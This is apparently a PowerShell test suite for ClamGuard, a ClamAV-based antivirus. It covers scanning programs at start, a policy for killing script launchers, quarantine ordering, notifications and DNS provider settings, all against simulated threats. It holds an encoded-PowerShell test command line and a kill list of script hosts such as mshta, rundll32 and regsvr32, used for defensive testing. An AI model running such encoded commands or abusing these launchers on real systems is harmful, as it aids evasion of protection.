    try { $w.Handle(12, 'bad.exe'); $psF.Ticks['C:\Users\a\Downloads\bad.exe'] = 5; $w.Handle(12, 'bad.exe') } catch { $okScan = $false }
    $psF.ThrowOnScan = $false
    Check 'Al arrancar: un fallo del analisis no sale de Handle' $okScan

    $psWatcher = $psF.New($psSrc)
    $psWatcher.Start()
    $okRaise = $true
    try {
        $psF.ThrowOnImage = $true
        $psSrc.Raise(12, 'bad.exe')
        $psF.ThrowOnImage = $false
        $psF.ThrowOnScan = $true
        $psF.Ticks['C:\Users\a\Downloads\bad.exe'] = 6
        $psSrc.Raise(12, 'bad.exe')
    } catch { $okRaise = $false }
    $psF.ThrowOnScan = $false
    $idle1 = $psWatcher.WaitIdle(5000)
    $psF.Threats.Clear()
    $psF.Ticks['C:\Users\a\Downloads\bad.exe'] = 7
    $psSrc.Raise(12, 'bad.exe')
    $idle2 = $psWatcher.WaitIdle(5000)
    Check 'Al arrancar: una excepcion en Started no se propaga a la fuente' ($okRaise -and $idle1)
    Check 'Al arrancar: tras un fallo, el siguiente arranque se sigue analizando en segundo plano' ($idle2 -and ($psF.Threats -join ',') -eq 'C:\Users\a\Downloads\bad.exe|Win.Trojan.Test') ($psF.Threats -join ',')
    $psWatcher.Stop()
    $psWatcher = $null

    # Reintentos de la suscripcion: 30 s, 2 min, 10 min y despues cada 10 min.
    $PSW = [ClamGuard.ProcessStartWatcher]
    $exp = @(30, 120, 600, 600, 600)
    $got = @(0..4 | ForEach-Object { [int]$PSW::RetryDelay($_).TotalSeconds })
    Check 'Al arrancar: esperas de los reintentos 30 s, 2 min, 10 min, 10 min...' (($got -join ',') -eq ($exp -join ',')) ($got -join ',')
    $rSrc = New-Object PsFakeSource
    $rSrc.FailFirst = 3
    $rF = New-Object PsFake
    $psWatcher = $rF.New($rSrc)
    $psWatcher.Start()
    $deadline = [DateTime]::UtcNow.AddSeconds(5)
    while ($rSrc.StartCalls -lt 4 -and [DateTime]::UtcNow -lt $deadline) { Start-Sleep -Milliseconds 20 }
    Start-Sleep -Milliseconds 100
    $delaysText = (@($rF.Delays | ForEach-Object { [int]$_.TotalSeconds }) -join ',')
    $failLogs = @($rF.Logs | Where-Object { $_ -like '*WMI no responde*' })
    Check 'Al arrancar: la suscripcion fallida se reintenta con espera creciente' ($rSrc.StartCalls -eq 4 -and $delaysText -eq '30,120,600') ("intentos=" + $rSrc.StartCalls + " esperas=" + $delaysText)
    Check 'Al arrancar: un registro por intento fallido' ($failLogs.Count -eq 3) ($rF.Logs -join ' / ')
    $rSrc.Fault('suscripcion caida')
    $deadline = [DateTime]::UtcNow.AddSeconds(5)
    while ($rSrc.StartCalls -lt 5 -and [DateTime]::UtcNow -lt $deadline) { Start-Sleep -Milliseconds 20 }
    Check 'Al arrancar: si la suscripcion se cae se vuelve a suscribir' ($rSrc.StartCalls -eq 5 -and @($rF.Logs | Where-Object { $_ -like '*suscripcion caida*' }).Count -eq 1) ("intentos=" + $rSrc.StartCalls + " " + ($rF.Logs -join ' / '))
    $psWatcher.Stop()
    Check 'Al arrancar: Stop detiene la fuente' ($rSrc.StopCalls -ge 1 -and -not $psWatcher.IsRunning)
    $psWatcher = $null

    # Cambio de firmas: la marca de la base de datos cambia.
    New-Item -ItemType Directory -Path $psDb -Force | Out-Null
    $dbFile = Join-Path $psDb 'daily.cvd'
    [IO.File]::WriteAllText($dbFile, 'uno')
    $st1 = $PSW::DatabaseStamp($psDb)
    [IO.File]::WriteAllText($dbFile, 'uno-dos')
    [IO.File]::SetLastWriteTimeUtc($dbFile, [DateTime]::UtcNow.AddMinutes(1))
    $st2 = $PSW::DatabaseStamp($psDb)
    Check 'Al arrancar: la marca de las firmas cambia al actualizarse' ($st1 -ne $st2 -and $PSW::DatabaseStamp($psDb) -eq $st2)

    # Ajustes.
    $defaults = New-Object ClamGuard.AppSettings
    Check 'Al arrancar: activado por defecto' ($defaults.ScanOnProcessStart)
    $sj = Join-Path $env:CLAMGUARD_DATA 'settings.json'
    $sjBackup = [IO.File]::ReadAllText($sj)
    try {
        $legacy = $sjBackup -replace '"ScanOnProcessStart"\s*:\s*(true|false)\s*,?', ''
        [IO.File]::WriteAllText($sj, $legacy)
        $mig = [ClamGuard.AppSettings]::Load()
        Check 'Al arrancar: migracion, true si falta en settings.json' ($mig.ScanOnProcessStart -and $legacy -notmatch 'ScanOnProcessStart')
        $mig.ScanOnProcessStart = $false
        $mig.Save()
        Check 'Al arrancar: Ajustes guarda y lee ScanOnProcessStart' (-not ([ClamGuard.AppSettings]::Load()).ScanOnProcessStart)
    } finally {
        [IO.File]::WriteAllText($sj, $sjBackup)
    }

    # Interruptor en la pagina Ajustes.
    $cgSettings = [ClamGuard.AppSettings]::Load()
    $cgSettings.OnAccessEnabled = $true
    $cgSettings.ScanOnProcessStart = $true
    $cgSettings.Save()
    $pairPs = New-SettingsTestPage
    $psForm = $pairPs[0]; $psPage = $pairPs[1]
    $tgl = $psPage.ProcessStartToggle
    Check 'Ajustes: interruptor de analizar al arrancar, cargado y activo' ($tgl -ne $null -and $tgl.Checked -and $tgl.Enabled)
    $psPage.OnAccessToggle.Toggle()
    Check 'Ajustes: sin proteccion en tiempo real el interruptor se desactiva' (-not $tgl.Enabled)
    $psPage.OnAccessToggle.Toggle()
    Check 'Ajustes: con proteccion en tiempo real vuelve a estar activo' ($tgl.Enabled)
    $tgl.Toggle()
    $savedPs = $psPage.TrySave()
    Check 'Ajustes: guardar el interruptor persiste ScanOnProcessStart' ($savedPs -and -not ([ClamGuard.AppSettings]::Load()).ScanOnProcessStart)
    $labelEs = 'Analizar los programas al arrancarlos'
    $cgSettings.ScanOnProcessStart = $true
    $cgSettings.Save()

    # Ingles.
    [ClamGuard.L10n]::Load('en')
    $enLabel = [ClamGuard.L10n]::Tr($labelEs)
    $descEs = [ClamGuard.ProcessStartWatcher]::SettingDescription
    $enDesc = [ClamGuard.L10n]::Tr($descEs)
    $evEs = [ClamGuard.ProcessStartWatcher]::StoppedEventPrefix + 'C:\x\malo.exe'
    $enEv = [ClamGuard.L10n]::Tr($evEs)
    [ClamGuard.L10n]::Load('es-ES')
    Check 'Al arrancar: textos en ingles' ($enLabel -eq 'Scan programs when they start' -and $enDesc -ne $descEs -and $enEv -eq 'Malicious program stopped: C:\x\malo.exe') ($enLabel + ' / ' + $enDesc + ' / ' + $enEv)
} catch {
    Check 'Al arrancar: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($psWatcher -ne $null) { try { $psWatcher.Stop() } catch { } }
    if ($psForm -ne $null) { try { $psForm.Dispose() } catch { } }
    try { [ClamGuard.L10n]::Load('es-ES') } catch { }
    if (Test-Path $psDb) { Remove-Item $psDb -Recurse -Force -ErrorAction SilentlyContinue }
}

Section 'Proteccion: al arrancar, corte del lanzador y resultado de la accion'
$lfDir = Join-Path ([IO.Path]::GetTempPath()) ('ClamGuardTest-lf-' + [Guid]::NewGuid().ToString('N'))
$lfMf = $null
$LTA = [ClamGuard.ThreatActions]
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class LfKill
{
    public List<int> Killed = new List<int>();
    public ClamGuard.KillOutcome Kill(ClamGuard.ProcessIdentity p) { Killed.Add(p.Pid); return ClamGuard.KillOutcome.Exited; }
    public Func<ClamGuard.ProcessIdentity, ClamGuard.KillOutcome> AsFunc() { return Kill; }
}
public class LfWatch
{
    public List<string> Launcher = new List<string>();
    public List<string> Plain = new List<string>();
    public LfKill Kills = new LfKill();
    public Dictionary<int, string> Images = new Dictionary<int, string>();
    public Dictionary<string, string> Infected = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
    public ClamGuard.ProcessIdentity Identity(int pid)
    {
        string image;
        if (!Images.TryGetValue(pid, out image)) return null;
        ClamGuard.ProcessIdentity p = new ClamGuard.ProcessIdentity();
        p.Pid = pid; p.StartTime = 700 + pid; p.Image = image;
        return p;
    }
    public string ImageOf(int pid) { ClamGuard.ProcessIdentity p = Identity(pid); return p == null ? null : p.Image; }
    public ClamGuard.ClamdScanResult Scan(string path)
    {
        string sig;
        if (Infected.TryGetValue(path, out sig))
        {
            ClamGuard.ClamdScanResult r = new ClamGuard.ClamdScanResult();
            r.Infected = true; r.Signature = sig;
            return r;
        }
        return ClamGuard.ClamdScanResult.CleanResult();
    }
    public bool Trusted(string path) { return path != null && path.StartsWith(@"C:\Windows\", StringComparison.OrdinalIgnoreCase); }
    public bool Never(string path) { return false; }
    public void OnThreat(string path, string signature) { Plain.Add(path + "|" + signature); }
    public void OnLauncher(string path, string signature, ClamGuard.ProcessIdentity launcher)
    {
        Launcher.Add(path + "|" + signature + "|" + launcher.Pid + "|" + launcher.StartTime);
        ClamGuard.ProcessTerminator.StopLauncher(launcher, path, signature, Kills.AsFunc(), Never, Never);
    }
    public string StampOf(string path) { return "1|1"; }
    public ClamGuard.ProcessStartWatcher New()
    {
        ClamGuard.ProcessStartWatcher w = new ClamGuard.ProcessStartWatcher(null, ImageOf, Scan, Trusted, Never, OnThreat,
            delegate { return DateTime.UtcNow; });
        w.StampOf = StampOf;
        w.IdentityOf = Identity;
        w.OnLauncherThreat = OnLauncher;
        w.Log = delegate (ClamGuard.LogLevel l, string m) { };
        return w;
    }
}
"@
    $PKP = [ClamGuard.ProcessKillPolicy]
    $KD = [ClamGuard.KillDecision]
    $never = [Func[string, bool]]{ param($s) $false }
    $always = [Func[string, bool]]{ param($s) $true }
    $psExe = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
    $sys32 = Join-Path $env:WINDIR 'System32'

    # Politica del lanzador.
    Check 'Lanzador: powershell con carga util maliciosa se corta' ($PKP::DecideLauncher($psExe, 'C:\t\a.ps1', 'Win.Trojan.X', $never, $never) -eq $KD::Kill)
    $notKill = @()
    foreach ($img in @((Join-Path $sys32 'lsass.exe'), (Join-Path $sys32 'svchost.exe'), (Join-Path $env:WINDIR 'explorer.exe'), (Join-Path $sys32 'csrss.exe'), 'C:\Windows\System32\notepad.exe', $null)) {
        if ($PKP::DecideLauncher($img, 'C:\t\a.ps1', 'Win.Trojan.X', $never, $never) -eq $KD::Kill) { $notKill += [string]$img }
    }
    Check 'Lanzador: lsass, svchost, explorer, csrss y lo que no es lanzador nunca' ($notKill.Count -eq 0) ($notKill -join ',')
    $known = @('cmd.exe','pwsh.exe','wscript.exe','cscript.exe','mshta.exe','rundll32.exe','regsvr32.exe','msiexec.exe')
    $missed = @($known | Where-Object { $PKP::DecideLauncher((Join-Path $sys32 $_), 'C:\t\x.bin', 'Win.Trojan.X', $never, $never) -ne $KD::Kill })
    Check 'Lanzador: los lanzadores conocidos se cortan con carga util maliciosa' ($missed.Count -eq 0) ($missed -join ',')
    Check 'Lanzador: heuristica con la carga util firmada no se corta' ($PKP::DecideLauncher($psExe, 'C:\t\a.dll', 'Heuristics.Encrypted.Zip', $always, $never) -eq $KD::SignedHeuristic)
    Check 'Lanzador: heuristica con la carga util sin firma se corta' ($PKP::DecideLauncher($psExe, 'C:\t\a.ps1', 'PUA.Win.Tool', $never, $never) -eq $KD::Kill)
    Check 'Lanzador: carga util permitida no se corta' ($PKP::DecideLauncher($psExe, 'C:\t\a.ps1', 'Win.Trojan.X', $never, $always) -eq $KD::Allowed)

    # Corte del PID exacto con un kill falso.
    $mk = { param($procId, $img) $p = New-Object ClamGuard.ProcessIdentity; $p.Pid = $procId; $p.StartTime = 5000 + $procId; $p.Image = $img; $p }
    $k = New-Object LfKill
    $rep = [ClamGuard.ProcessTerminator]::StopLauncher((& $mk 13 $psExe), 'C:\t\a.ps1', 'Win.Trojan.X', $k.AsFunc(), $never, $never)
    Check 'Lanzador: se corta solo ese PID' ((($k.Killed) -join ',') -eq '13' -and $rep.Stopped -eq 1 -and $rep.Note -eq 'Proceso detenido (PID 13)') ((($k.Killed) -join ',') + ' / ' + $rep.Note)
    $k = New-Object LfKill
    $rep = [ClamGuard.ProcessTerminator]::StopLauncher((& $mk 14 (Join-Path $sys32 'lsass.exe')), 'C:\t\a.ps1', 'Win.Trojan.X', $k.AsFunc(), $never, $never)
    $rep2 = [ClamGuard.ProcessTerminator]::StopLauncher((& $mk 15 (Join-Path $sys32 'svchost.exe')), 'C:\t\a.dll', 'Win.Trojan.X', $k.AsFunc(), $never, $never)
    $rep3 = [ClamGuard.ProcessTerminator]::StopLauncher((& $mk 4 $psExe), 'C:\t\a.ps1', 'Win.Trojan.X', $k.AsFunc(), $never, $never)
    Check 'Lanzador: lsass, svchost y PID 4 nunca se cortan' ($k.Killed.Count -eq 0 -and $rep.Stopped -eq 0 -and $rep2.Stopped -eq 0 -and $rep3.Stopped -eq 0 -and $rep.Note -eq 'No se ha detenido: protegido') ((($k.Killed) -join ',') + ' / ' + $rep.Note)
    $rep = [ClamGuard.ProcessTerminator]::StopLauncher((& $mk 16 $psExe), 'C:\t\a.dll', 'Heuristics.Encrypted.Zip', $k.AsFunc(), $always, $never)
    Check 'Lanzador: heuristica firmada, no se corta y la nota lo dice' ($k.Killed.Count -eq 0 -and $rep.Note -eq [ClamGuard.ProcessTerminator]::NoteSignedHeuristic) $rep.Note

    # El vigilante lleva el PID y la hora de inicio hasta el corte.
    $lw = New-Object LfWatch
    $lw.Images[13] = $psExe
    $lw.Images[20] = $psExe
    $lw.Images[21] = 'C:\Users\a\Downloads\malo.exe'
    $lw.Infected['C:\t\evil.ps1'] = 'Win.Trojan.Ps'
    $lw.Infected['C:\Users\a\Downloads\malo.exe'] = 'Win.Trojan.Exe'
    $lwW = $lw.New()
    $lwW.Handle(13, 'powershell.exe -File C:\t\evil.ps1')
    $lwW.Handle(20, 'powershell.exe -enc AAA')
    Check 'Al arrancar: el lanzador con carga util maliciosa llega con su PID y hora de inicio' ((($lw.Launcher) -join ',') -eq 'C:\t\evil.ps1|Win.Trojan.Ps|13|713' -and $lw.Plain.Count -eq 0) ((($lw.Launcher) -join ',') + ' / ' + (($lw.Plain) -join ','))
    Check 'Al arrancar: se corta el PID 13 y no otro powershell (PID 20)' ((($lw.Kills.Killed) -join ',') -eq '13') (($lw.Kills.Killed) -join ',')
    $lwW.Handle(21, 'malo.exe')
    Check 'Al arrancar: un programa (no lanzador) va por onThreat' ((($lw.Plain) -join ',') -eq 'C:\Users\a\Downloads\malo.exe|Win.Trojan.Exe' -and $lw.Launcher.Count -eq 1) (($lw.Plain) -join ',')

    # Apply devuelve el resultado; el corte del lanzador va primero y tras las exclusiones.
    New-Item -ItemType Directory -Path $lfDir -Force | Out-Null
    $rec = New-Object TaRec
    $LTA::StopProcesses = $rec.StopFunc()
    $LTA::Quarantine = $rec.QuarantineFunc()
    $LTA::Wait = $rec.WaitFunc()
    $lfLog = New-Object System.Collections.Generic.List[string]
    $lfLogger = [Action[ClamGuard.LogLevel, string]]{ param($l, $m) $lfLog.Add("$l|$m") }
    $f1 = Join-Path $lfDir 'evil.ps1'
    [IO.File]::WriteAllText($f1, 'malo')
    $first = [Func[ClamGuard.KillReport]]{ $rec.Calls.Add('launcher'); $r = New-Object ClamGuard.KillReport; $r.Stopped = 1; $r.Note = 'Proceso detenido (PID 13)'; $r }
    $res = $LTA::Apply((New-Object ClamGuard.AppSettings), $f1, 'Win.Trojan.Lf', $lfLogger, [ClamGuard.ThreatActions]::NoteProcessStart, $first)
    $h1 = @([ClamGuard.ThreatHistory]::Load() | Where-Object { [string]::Equals($_.Path, [IO.Path]::GetFullPath($f1), [StringComparison]::OrdinalIgnoreCase) })
    Check 'Apply: corta el lanzador primero, luego el resto y la cuarentena' ((($rec.Calls) -join ',') -eq 'launcher,stop,quarantine') (($rec.Calls) -join ',')
    Check 'Apply: devuelve lo cortado y el resultado' ($res.Acted -and $res.Stopped -eq 2 -and $res.Outcome -eq [ClamGuard.ThreatActionOutcome]::Done) ("acted=" + $res.Acted + " stopped=" + $res.Stopped + " outcome=" + $res.Outcome)
    Check 'Apply: el historial dice que se detecto al arrancar y que se detuvo' ($h1.Count -ge 1 -and $h1[0].Action.Contains('Detectado al arrancar') -and $h1[0].Action.Contains('Proceso detenido (PID 13)')) (($h1 | ForEach-Object { $_.Action }) -join ' / ')
    Check 'Al arrancar: el evento dice detenido solo si se corto' ([ClamGuard.ProcessStartWatcher]::ThreatEventText($f1, $res) -eq ('Programa malicioso detenido: ' + $f1))

    $LTA::StopProcesses = [TaSafe]::Stop()
    $f2 = Join-Path $lfDir 'nada.exe'
    [IO.File]::WriteAllText($f2, 'malo')
    $res2 = $LTA::Apply((New-Object ClamGuard.AppSettings), $f2, 'Win.Trojan.Lf2', $lfLogger)
    Check 'Apply: sin corte devuelve Stopped 0' ($res2.Acted -and $res2.Stopped -eq 0 -and $res2.Outcome -eq [ClamGuard.ThreatActionOutcome]::Done) ("stopped=" + $res2.Stopped + " outcome=" + $res2.Outcome)
    Check 'Al arrancar: sin corte el evento no dice detenido' ([ClamGuard.ProcessStartWatcher]::ThreatEventText($f2, $res2) -eq ('Programa malicioso detectado al arrancar: ' + $f2)) ([ClamGuard.ProcessStartWatcher]::ThreatEventText($f2, $res2))
    Check 'Al arrancar: sin resultado el evento no dice detenido' ([ClamGuard.ProcessStartWatcher]::ThreatEventText($f2, $null) -eq ('Programa malicioso detectado al arrancar: ' + $f2))

    $rec.Calls.Clear()
    $exSettings = New-Object ClamGuard.AppSettings
    $exSettings.ExcludedPaths.Add($lfDir)
    $f3 = Join-Path $lfDir 'excluido.ps1'
    [IO.File]::WriteAllText($f3, 'malo')
    $res3 = $LTA::Apply($exSettings, $f3, 'Win.Trojan.Lf3', $lfLogger, [ClamGuard.ThreatActions]::NoteProcessStart, $first)
    Check 'Apply: una ruta excluida no corta el lanzador ni actua' ((-not $res3.Acted) -and $rec.Calls.Count -eq 0 -and $res3.Stopped -eq 0 -and (Test-Path $f3)) (($rec.Calls) -join ',')

    # Globo: "Programa malicioso detenido: X" solo para un corte al arrancar.
    $now = [DateTime]::UtcNow
    $recs = New-Object 'System.Collections.Generic.List[ClamGuard.ThreatRecord]'
    $r1 = New-Object ClamGuard.ThreatRecord; $r1.Utc = $now; $r1.Path = 'C:\x\malo.exe'; $r1.Action = 'cuarentena. Detectado al arrancar. Proceso detenido (PID 12)'
    $recs.Add($r1)
    $MF = [ClamGuard.MainForm]
    Check 'Globo al arrancar: con corte, Programa malicioso detenido: X' ($MF::ProcessStartBalloonTitle('C:\x\malo.exe', $now, $recs) -eq 'Programa malicioso detenido: malo.exe') ([string]$MF::ProcessStartBalloonTitle('C:\x\malo.exe', $now, $recs))
    $r1.Action = 'cuarentena. Detectado al arrancar. No se ha detenido: protegido'
    Check 'Globo al arrancar: sin corte, globo normal' ($null -eq $MF::ProcessStartBalloonTitle('C:\x\malo.exe', $now, $recs))
    $r1.Action = 'cuarentena. Proceso detenido (PID 12)'
    Check 'Globo al arrancar: un corte que no es del arranque, globo normal' ($null -eq $MF::ProcessStartBalloonTitle('C:\x\malo.exe', $now, $recs))

    $lfBalloons = New-Object System.Collections.ArrayList
    $lfHook = [Action[string, string, System.Windows.Forms.ToolTipIcon]]{ param($t, $x, $i) [void]$lfBalloons.Add([string]$t + '|' + [string]$x) }
    $lfMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $lfMf.BalloonHook = $lfHook
    $lfMf.CheckThreatNotification()
    $lfBalloons.Clear()
    $gp = Join-Path $lfDir 'globo.exe'
    [ClamGuard.ThreatHistory]::Add($gp, 'Win.Trojan.Globo', 'cuarentena. Detectado al arrancar. Proceso detenido (PID 31)', '')
    [ClamGuard.StateStore]::RecordThreat($gp, 'Win.Trojan.Globo')
    $lfMf.CheckThreatNotification()
    Check 'Globo al arrancar: la bandeja muestra Programa malicioso detenido' ($lfBalloons.Count -eq 1 -and $lfBalloons[0].StartsWith('Programa malicioso detenido: globo.exe|')) ($lfBalloons -join ' / ')
    $gp2 = Join-Path $lfDir 'normal.exe'
    [ClamGuard.ThreatHistory]::Add($gp2, 'Win.Trojan.Normal', 'cuarentena. Proceso detenido (PID 32)', '')
    Start-Sleep -Milliseconds 20
    [ClamGuard.StateStore]::RecordThreat($gp2, 'Win.Trojan.Normal')
    $lfMf.CheckThreatNotification()
    Check 'Globo: las demas detecciones no cambian' ($lfBalloons.Count -eq 2 -and $lfBalloons[1].StartsWith('ClamGuard: amenaza detectada y se ha detenido el proceso|')) ($lfBalloons -join ' / ')
    [ClamGuard.L10n]::Load('en')
    $gp3 = Join-Path $lfDir 'ingles.exe'
    [ClamGuard.ThreatHistory]::Add($gp3, 'Win.Trojan.En', 'cuarentena. Detectado al arrancar. Proceso detenido (PID 33)', '')
    Start-Sleep -Milliseconds 20
    [ClamGuard.StateStore]::RecordThreat($gp3, 'Win.Trojan.En')
    $lfMf.CheckThreatNotification()
    $enAction = [ClamGuard.ThreatHistory]::TranslateAction('cuarentena. Detectado al arrancar. Proceso detenido (PID 12)')
    $enNeutral = [ClamGuard.L10n]::Tr('Programa malicioso detectado al arrancar: C:\x\a.exe')
    [ClamGuard.L10n]::Load('es-ES')
    Check 'Ingles: globo Malicious program stopped' ($lfBalloons.Count -eq 3 -and $lfBalloons[2].StartsWith('Malicious program stopped: ingles.exe|')) ($lfBalloons -join ' / ')
    Check 'Ingles: historial detectado al arrancar' ($enAction -eq 'quarantined. Detected at program start. Process stopped (PID 12)') $enAction
    Check 'Ingles: evento sin corte' ($enNeutral -eq 'Malicious program detected at program start: C:\x\a.exe') $enNeutral
} catch {
    Check 'Lanzador y resultado: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($lfMf -ne $null) { try { $lfMf.Dispose() } catch { } }
    try { [ClamGuard.L10n]::Load('es-ES') } catch { }
    try {
        $LTA::StopProcesses = [TaSafe]::Stop()
        $LTA::StopConfirmedProcesses = [TaSafe]::Stop()
        $LTA::Wait = [TaSafe]::Wait()
        $LTA::Quarantine = $null
    } catch { }
    if (Test-Path $lfDir) { Remove-Item $lfDir -Recurse -Force -ErrorAction SilentlyContinue }
}

Section 'Proteccion: al arrancar, parar durante la suscripcion'
$rsW = $null
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Threading;
public class PsSlowSource : ClamGuard.IProcessStartSource
{
    public event Action<int, string> Started;
    private readonly object _l = new object();
    public int Active;
    public int MaxActive;
    public int Starts;
    public int StartDelayMs = 150;
    public void Start()
    {
        Thread.Sleep(StartDelayMs);
        lock (_l) { Starts++; Active++; if (Active > MaxActive) MaxActive = Active; }
    }
    public void Stop() { lock (_l) { if (Active > 0) Active--; } }
    public void Raise() { if (Started != null) Started(1, null); }
}
"@
    $rsSrc = New-Object PsSlowSource
    $rsF = New-Object PsFake
    $rsW = $rsF.New($rsSrc)
    for ($i = 0; $i -lt 3; $i++) { $rsW.Start(); Start-Sleep -Milliseconds 30; $rsW.Stop() }
    $rsW.Start()
    $deadline = [DateTime]::UtcNow.AddSeconds(5)
    while ($rsSrc.Active -lt 1 -and [DateTime]::UtcNow -lt $deadline) { Start-Sleep -Milliseconds 20 }
    Start-Sleep -Milliseconds 500
    Check 'Al arrancar: Start/Stop rapidos dejan como mucho una suscripcion activa' ($rsSrc.MaxActive -le 1 -and $rsSrc.Active -eq 1) ("max=" + $rsSrc.MaxActive + " activas=" + $rsSrc.Active + " inicios=" + $rsSrc.Starts)
    $rsW.Stop()
    Start-Sleep -Milliseconds 500
    Check 'Al arrancar: tras el ultimo Stop no queda ninguna suscripcion' ($rsSrc.Active -eq 0 -and -not $rsW.IsRunning) ("activas=" + $rsSrc.Active)
    # Stop mientras la fuente aun se esta suscribiendo (no espera a que termine).
    $rsSrc.StartDelayMs = 600
    $rsW.Start()
    Start-Sleep -Milliseconds 50
    $rsW.Stop()
    $rsW.Start()
    $rsW.Stop()
    Start-Sleep -Milliseconds 2000
    Check 'Al arrancar: Stop durante una suscripcion lenta no la deja activa' ($rsSrc.Active -eq 0 -and $rsSrc.MaxActive -le 1) ("max=" + $rsSrc.MaxActive + " activas=" + $rsSrc.Active)
} catch {
    Check 'Parar durante la suscripcion: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($rsW -ne $null) { try { $rsW.Stop() } catch { } }
}

Section 'Proteccion: DNS, proveedores y copia de seguridad'
try {
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Collections.Generic;
public class DnsFakeNet : ClamGuard.INetworkConfig, ClamGuard.IDohTemplates
{
    public List<ClamGuard.AdapterDns> List = new List<ClamGuard.AdapterDns>();
    public List<string> Calls = new List<string>();
    public HashSet<string> Templates = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public List<string> Removed = new List<string>();
    public List<string> Resolved = new List<string>();
    public bool Healthy = true;
    public bool Doh;
    public string ThrowOn;
    public string ThrowOnServers;
    public int Flushes;

    public ClamGuard.AdapterDns Add(string id, string name, string description, bool dhcp, string[] servers4, bool hasV6)
    {
        ClamGuard.AdapterDns a = new ClamGuard.AdapterDns();
        a.Id = id; a.Name = name; a.Description = description;
        a.HasIPv6 = hasV6; a.Dhcp4 = dhcp; a.Dhcp6 = true;
        a.Servers4 = servers4 ?? new string[0];
        a.Servers6 = new string[0];
        List.Add(a);
        return a;
    }
    public ClamGuard.AdapterDns Get(string id)
    {
        foreach (ClamGuard.AdapterDns a in List) if (a.Id == id) return a;
        return null;
    }
    public string S4(string id) { return string.Join(",", Get(id).Servers4); }
    public string S6(string id) { return string.Join(",", Get(id).Servers6); }
    public int CallsFor(string id)
    {
        int n = 0;
        foreach (string c in Calls) if (c.Split(':')[1] == id) n++;
        return n;
    }
    public string Joined() { return string.Join(" | ", Calls); }

    public IList<ClamGuard.AdapterDns> Adapters()
    {
        List<ClamGuard.AdapterDns> copy = new List<ClamGuard.AdapterDns>();
        foreach (ClamGuard.AdapterDns a in List)
        {
            ClamGuard.AdapterDns c = new ClamGuard.AdapterDns();
            c.Id = a.Id; c.Name = a.Name; c.Description = a.Description; c.IsVirtualOrVpn = a.IsVirtualOrVpn;
            c.HasIPv6 = a.HasIPv6; c.Dhcp4 = a.Dhcp4; c.Dhcp6 = a.Dhcp6;
            c.Servers4 = (string[])a.Servers4.Clone(); c.Servers6 = (string[])a.Servers6.Clone();
            c.DohMode = a.DohMode;
            copy.Add(c);
        }
        return copy;
    }
    public void SetDns(string id, string[] v4, string[] v6)
    {
        Calls.Add("dns:" + id + ":" + (v4 == null ? "-" : string.Join(",", v4)) + ":" + (v6 == null ? "-" : string.Join(",", v6)));
        if (id == ThrowOn) throw new InvalidOperationException("adaptador ocupado");
        if (v4 != null && ThrowOnServers != null && string.Join(",", v4) == ThrowOnServers) throw new InvalidOperationException("adaptador ocupado al restaurar");
        ClamGuard.AdapterDns a = Get(id);
        if (v4 != null) { a.Dhcp4 = false; a.Servers4 = Canon(v4); }
        if (v6 != null) { a.Dhcp6 = false; a.Servers6 = Canon(v6); }
    }
    // Windows guarda y devuelve las direcciones en forma canonica.
    public static string[] Canon(string[] list)
    {
        string[] r = new string[list.Length];
        for (int i = 0; i < list.Length; i++) r[i] = System.Net.IPAddress.Parse(list[i]).ToString();
        return r;
    }
    public void SetDhcp(string id)
    {
        Calls.Add("dhcp:" + id);
        ClamGuard.AdapterDns a = Get(id);
        a.Dhcp4 = true; a.Dhcp6 = true; a.Servers4 = new string[0]; a.Servers6 = new string[0];
    }
    public void SetDoh(string id, string template, string mode)
    {
        Calls.Add("doh:" + id + ":" + (template ?? "-") + "|" + (mode ?? "-"));
        ClamGuard.AdapterDns a = Get(id);
        a.DohMode = mode;
        if (template != null)
        {
            foreach (string s in a.Servers4) Templates.Add(s);
            foreach (string s in a.Servers6) Templates.Add(s);
        }
    }
    public bool Resolves(string host) { Resolved.Add(host); return Healthy; }
    public void FlushCache() { Flushes++; }
    public bool SupportsDoh { get { return Doh; } }
    public bool HasDohTemplate(string server) { return Templates.Contains(server); }
    public void RemoveDohTemplate(string server) { Removed.Add(server); Templates.Remove(server); }
}
"@
    function New-DnsNet {
        $n = New-Object DnsFakeNet
        [void]$n.Add('wifi', 'Wi-Fi', 'Intel(R) Wi-Fi 6 AX201 160MHz', $true, $null, $true)
        [void]$n.Add('eth', 'Ethernet', 'Realtek PCIe GbE Family Controller', $false, [string[]]@('192.168.1.1'), $false)
        [void]$n.Add('hv', 'vEthernet (Default Switch)', 'Hyper-V Virtual Ethernet Adapter', $false, [string[]]@('172.20.0.1'), $false)
        return ,$n
    }
    $dnsFile = Join-Path $env:CLAMGUARD_DATA 'dns-backup.json'
    $cf = 'Cloudflare'; $ag = 'AdGuard'; $cu = 'Custom'
    $cfT = 'https://security.cloudflare-dns.com/dns-query'
    $agT = 'https://dns.adguard-dns.com/dns-query'

    # Valores exactos de los proveedores.
    $pi = [ClamGuard.DnsProviders]::Get($cf, '', '')
    Check 'DNS: Cloudflare con sus valores exactos' ((($pi.V4 -join ',') -eq '1.1.1.2,1.0.0.2') -and (($pi.V6 -join ',') -eq '2606:4700:4700::1112,2606:4700:4700::1002') -and $pi.DohTemplate -eq $cfT) (($pi.V4 -join ',') + ' ' + ($pi.V6 -join ',') + ' ' + $pi.DohTemplate)
    $pi = [ClamGuard.DnsProviders]::Get($ag, '', '')
    Check 'DNS: AdGuard con sus valores exactos' ((($pi.V4 -join ',') -eq '94.140.14.14,94.140.15.15') -and (($pi.V6 -join ',') -eq '2a10:50c0::ad1:ff,2a10:50c0::ad2:ff') -and $pi.DohTemplate -eq $agT) (($pi.V4 -join ',') + ' ' + ($pi.V6 -join ',') + ' ' + $pi.DohTemplate)
    $pi = [ClamGuard.DnsProviders]::Get($cu, '192.168.1.53, 192.168.1.54', '')
